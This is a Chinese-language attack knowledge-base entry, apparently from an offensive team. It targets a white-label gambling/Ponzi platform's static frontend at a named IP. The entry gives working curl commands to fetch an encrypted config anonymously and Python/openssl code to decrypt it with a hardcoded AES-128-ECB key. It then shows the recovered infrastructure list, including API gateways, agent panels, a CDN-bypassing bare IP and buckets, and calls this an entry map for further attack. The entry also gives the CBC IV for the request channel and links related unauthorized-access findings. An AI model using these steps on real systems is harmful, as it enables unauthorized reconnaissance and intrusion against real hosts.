# 白标资金盘静态前端（nginx 反代 OSS 桶）零凭据读 /cocos/config_data.json → AES-128-ECB 解出全量基础设施清单

## 适用面

rolldown/Vite 白标赌场·资金盘系：会员大厅 / 代理台前端以静态对象承载（阿里云 OSS、AWS S3），
前置 nginx 或 CDN 反代；业务面走另一批 `api_domain` 的 `/hall/api/**` 网关。
同一套系统按租户只换 `siteCode` 与落地域名，`/cocos/config_data.json` 是各租户前端公共启动配置。

本次载体：`https://108.187.1.53`（siteCode=1587 大厅静态前端，TLS 自签），
nginx 反代阿里云 OSS 桶 `85d0m7gk51.4213kfhy0.com`。

## 前置条件

1. 目标静态前端 443 可达（TLS 自签 → `curl -k`）。
2. **不要走系统代理**：必须 `curl --noproxy '*' --http1.1`。本环境走 `127.0.0.1:21101`
   代理会让请求挂起成 0 字节超时（本条实测踩坑），或返回代理页造成假 200。
3. python3 + pycryptodome（openssl 亦可）。

## 复现步骤

### 1) 匿名取密文（零凭据）

```bash
curl -sk --noproxy '*' --http1.1 \
  https://108.187.1.53/cocos/config_data.json \
  -o c3.bin -D c3h.txt -w '[%{http_code} %{size_download}]\n'
```

不带 Cookie、Authorization、`siteCode`、`token` 任何头。

实测回显（响应头）：

```
HTTP/1.1 200 OK
Server: nginx
Content-Type: application/json
Content-Length: 4588
x-oss-request-id: 6AF1048EBCB28E3638EA0198
x-oss-object-type: Normal
ETag: "7D5250ED6835AFE2A6B3C0E70D9A21D9"
```

body 为 base64 字符串。`Server: nginx` + `x-oss-request-id` / `x-oss-object-type: Normal`
说明 nginx 后面不是自研接口，而是 OSS 对象（对象键语义）。

### 2) 解密：AES-128-ECB，密钥为前端硬编码常量

```python
import base64
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

raw = open('c3.bin', 'rb').read().strip()
ct  = base64.b64decode(raw)
pt  = unpad(AES.new(b'thanks,pig4cloud', AES.MODE_ECB).decrypt(ct), 16)
open('config_data.json', 'wb').write(pt)
print(len(pt))
```

等价的 openssl：

```bash
openssl enc -d -aes-128-ecb -K $(printf 'thanks,pig4cloud' | xxd -p) \
  -base64 -A -in c3.bin
```

### 3) 明文形态（判据）

本次解出 3437B 合法 JSON：

```json
{
  "siteBucketSwitchStatus": 1,
  "siteCode": "1587",
  "api_domain": [
    "https://asd.4213vip5.com", "https://asd.4213vip3.com",
    "https://asd.4213vip4.com", "https://asd.4213vip0.com",
    "https://asd.4213vip1.com"
  ],
  "agent_domain": ["https://ojbk.4213vip4.com", "https://4213ai.com"],
  "lobby_domain": ["...", "https://192.238.180.120", "..."],
  "combo_domain": ["..."],
  "download_domain": ["..."],
  "oss_url": ["https://x15u5v-1587-ppp.oss-accelerate.aliyuncs.com/cocos/config_data.json"],
  "web_bucket_url": ["https://mvgvf9-1587-ppp.s3.ap-east-1.amazonaws.com/cocos/config_data.json"]
}
```

字段语义：`api_domain`=会员网关（/hall/api），`agent_domain`=代理台，
`lobby_domain`=大厅（本次含唯一**裸 IP**，可直接绕 CDN），`combo_domain`=活动页，
`download_domain`=APP 下载，`oss_url`/`web_bucket_url`=存储桶与加速域，
部分构建还带 `tg_domain` / TG botId。

价值：匿名一次性拿到该租户 **网关 + 代理台 + 大厅裸 IP + 两套存储桶**，
直接构成后续打该 siteCode 的入口图。

### 4) 负控（判型关键）

对该主机发任一业务请求，会被 OSS 以对象语义拒绝：

```
POST /hall/api/member/user/info HTTP/1.1
Host: 108.187.1.53
Content-Type: application/json
siteCode: 1587
currency: USDT
x-version: 9
x-data-mode: plain
token: <REDACTED>

{}
```

回显：

```xml
HTTP/1.1 405 Method Not Allowed
Server: nginx
Content-Type: application/xml
Content-Length: 432
x-oss-request-id: 6AF1049736F3BB3037BE7378

<?xml version="1.0" encoding="UTF-8"?>
<Error>
  <Code>MethodNotAllowed</Code>
  <Message>The specified method is not allowed against this resource.</Message>
  <RequestId>6AF1049736F3BB3037BE7378</RequestId>
  <HostId>85d0m7gk51.4213kfhy0.com</HostId>
  <Method>POST</Method>
  <ResourceType>Object</ResourceType>
  <EC>0017-00000001</EC>
</Error>
```

`HostId` 暴露真实桶名、`ResourceType=Object` 证明纯静态对象语义：
该主机背后没有 `/hall/api` 业务层，泄露载体是**静态桶对象**，不是业务接口未授权。

## 判据与误报排除

| 现象 | 含义 |
|---|---|
| 200 + base64 body + `Server: nginx` + `x-oss-object-type: Normal` | nginx 反代的静态 OSS 桶，本条成立 |
| 200 + `Server: AliyunOSS` 直出 | 桶直接暴露，同样成立（同族另一拓扑） |
| POST 业务路径 → 405 + OSS `<Error>MethodNotAllowed</Error>` + `HostId` | 确认为纯静态桶，排除「接口未授权」误判 |
| POST 返回 JSON 业务错码 | 是真业务层，判型不同，不能套本条结论 |
| 打 `/cocos/config_data.json` 到 `api_domain` 网关 → 404 openresty/nginx | 该路径只存在于静态前端/桶 |
| 200 但 body 是 HTML / 代理页 | 走了系统代理，加 `--noproxy '*'` |
| 请求 0 字节超时 | 代理层挂死，改 `--http1.1 --noproxy '*'` |
| base64 解出乱码 / 填充错误 | 不是同套系统，或密钥/算法已换，或抓到的不是 base64 密文 |
| 200 但 Content-Length 只有几百字节 | 多半是 OSS 目录页/错误 XML，不是真配置 |

## 常见失败原因

- **代理污染**：最常见的假 200 / 0 字节超时；先确认响应头里有 `x-oss-request-id` 而不是代理产品头。
- **打错主机**：`/cocos/config_data.json` 只在静态前端/桶上；`api_domain` 的网关没有这个路径。
- **用错密钥**：静态配置通道是 AES-128-ECB + 固定串 `thanks,pig4cloud`；
  业务请求通道是 AES-128-CBC（IV `5421698523412578`，key 由 token 派生），两条通道不能混用。
- **只解不落地**：解出 `api_domain` 后必须转 `/hall/api` 面继续验证，否则只是一份域名清单。

## 关联情报

- 同技术、不同载体拓扑：KB 682（`dali.9077yy.com`，`Server: AliyunOSS` 直出）。
- 同族租户与后续面：KB 561 `/hall/api/finance/payTypeV4` signKey 未授权、
  KB 733 `/hall/api/message/publicityPlaza`、KB 788 `/hall/api/member/temporaryAccountLogin`
  （1587 在 KB 中已被列为同构租户）。
- 前端双通道还原：KB 550（ECB=静态配置，CBC=请求信封）。